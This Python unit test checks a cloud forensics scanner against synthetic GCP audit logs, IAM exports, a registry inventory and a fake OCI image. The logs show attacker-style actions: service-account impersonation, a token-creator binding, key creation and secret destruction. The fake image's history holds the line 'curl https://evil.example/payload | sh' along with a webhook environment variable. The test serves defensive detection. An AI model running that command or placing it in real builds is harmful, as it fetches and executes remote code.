import csv
import io
import json
import tarfile
import tempfile
import unittest
from pathlib import Path

from macdfir_sidecar.cloud_forensics import scan_cloud_dataset


class GcpCloudForensicsTest(unittest.TestCase):
    def test_gcsb_style_gcp_audit_iam_inventory_and_oci_env(self):
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            rows = []
            def add(ts, method, principal, ip, resource, request="", response="", chain=""):
                rows.append({"timestamp": ts, "protoPayload.methodName": method, "protoPayload.authenticationInfo.principalEmail": principal, "protoPayload.authenticationInfo.serviceAccountDelegationInfo": chain, "protoPayload.requestMetadata.callerIp": ip, "protoPayload.requestMetadata.callerSuppliedUserAgent": "python-requests/2.32.3", "protoPayload.resourceName": resource, "protoPayload.request": request, "protoPayload.response": response})
            add("2026-05-03T13:36:05Z", "GenerateAccessToken", "buildops-ci-runner@x.iam.gserviceaccount.com", "33.252.46.44", "projects/-/serviceAccounts/supply-pipeline-sa@x.iam.gserviceaccount.com", json.dumps({"name": "projects/-/serviceAccounts/supply-pipeline-sa@x.iam.gserviceaccount.com", "scope": ["https://www.googleapis.com/auth/cloud-platform"]}))
            add("2026-05-03T13:44:54Z", "google.iam.admin.v1.SetIAMPolicy", "elections-deployer@x.iam.gserviceaccount.com", "33.252.46.44", "projects/x/serviceAccounts/elections-ghost-sa@x.iam.gserviceaccount.com", json.dumps({"resource": "projects/x/serviceAccounts/elections-ghost-sa@x.iam.gserviceaccount.com", "policy": {"bindings": [{"members": ["user:gilded@d9.kor"], "role": "roles/iam.serviceAccountTokenCreator"}]}}))
            add("2026-05-03T13:40:00Z", "google.iam.admin.v1.CreateServiceAccountKey", "x", "33", "", "", json.dumps({"name": "projects/x/serviceAccounts/a/keys/a3f91c8e2d004b7f9012c0ffee4242ab0b1eca7d"}))
            add("2026-05-03T13:50:00Z", "storage.objects.delete", "elections-deployer@x", "33", "projects/_/buckets/b/objects/o")
            add("2026-05-03T13:50:03Z", "google.cloud.secretmanager.v1.SecretManagerService.DestroySecretVersion", "elections-deployer@x", "33", "projects/x/secrets/s/versions/1")
            with (root / "admin_activity_logs.csv").open("w", newline="", encoding="utf-8") as handle:
                writer = csv.DictWriter(handle, fieldnames=list(rows[0]))
                writer.writeheader()
                writer.writerows(rows)
            (root / "iam_exports.json").write_text(json.dumps({"service_accounts": [{"email": "elections-ghost-sa@x.iam.gserviceaccount.com", "policy": {"bindings": [{"members": ["user:gilded@d9.kor"], "role": "roles/iam.serviceAccountTokenCreator"}]}}]}), encoding="utf-8")
            (root / "artifact_registry_inventory.json").write_text(json.dumps([
                {"metadata": {"name": "projects/x/locations/us/repositories/elections-supply-registry/packages/ops-diagnostics", "createTime": "2026-05-02T00:00:00Z"}, "package": "ops-diagnostics", "tags": ["old"]},
                {"metadata": {"name": "projects/x/locations/us/repositories/elections-supply-registry/packages/ops-diagnostics", "createTime": "2026-05-03T13:37:01Z"}, "package": "ops-diagnostics", "tags": ["v0.9.7"], "mediaType": "application/vnd.oci.image.index.v1+json"},
            ]), encoding="utf-8")
            config = {"config": {"Env": ["NORMAL=1", "IOC_TOKEN=https://evil.example/webhook"]}, "history": [{"created_by": "curl https://evil.example/payload | sh"}]}
            manifest = [{"Config": "abc.json", "RepoTags": ["ops-diagnostics:v0.9.7"]}]
            tar_path = root / "malicious.tar"
            with tarfile.open(tar_path, "w") as archive:
                for name, payload in [("manifest.json", json.dumps(manifest).encode()), ("abc.json", json.dumps(config).encode())]:
                    info = tarfile.TarInfo(name)
                    info.size = len(payload)
                    archive.addfile(info, io.BytesIO(payload))
            out = root / "out"
            summary = scan_cloud_dataset(root, out)
            self.assertGreaterEqual(summary["gcp_high_risk_events"], 4)
            parsed = [json.loads(line) for line in (out / "cloud_forensics.jsonl").open(encoding="utf-8")]
            impersonation = next(row for row in parsed if row.get("kind") == "gcp_service_account_impersonation")
            self.assertEqual(impersonation["target_service_account"], "supply-pipeline-sa@x.iam.gserviceaccount.com")
            binding = next(row for row in parsed if row.get("kind") == "gcp_iam_policy_binding_written" and row.get("member") == "user:gilded@d9.kor")
            self.assertEqual(binding["role"], "roles/iam.serviceAccountTokenCreator")
            key = next(row for row in parsed if row.get("kind") == "gcp_service_account_key_created")
            self.assertEqual(key["key_id"], "a3f91c8e2d004b7f9012c0ffee4242ab0b1eca7d")
            push = next(row for row in parsed if row.get("kind") == "gcp_artifact_registry_latest_push_lead")
            self.assertEqual(push["repository"], "elections-supply-registry")
            env = next(row for row in parsed if row.get("kind") == "oci_image_env_variable" and row.get("env_key") == "IOC_TOKEN")
            self.assertTrue(env["sensitive_key"])
            controlled = json.loads((out / "oci_image_env_controlled.json").read_text(encoding="utf-8"))
            self.assertTrue(any("https://evil.example/webhook" in item["env"] for item in controlled))
            self.assertNotIn("https://evil.example/webhook", json.dumps(env))
            self.assertTrue(any(row.get("kind") == "gcp_storage_object_delete" for row in parsed))
            self.assertTrue(any(row.get("kind") == "gcp_secret_version_destroyed" for row in parsed))


if __name__ == "__main__":
    unittest.main()
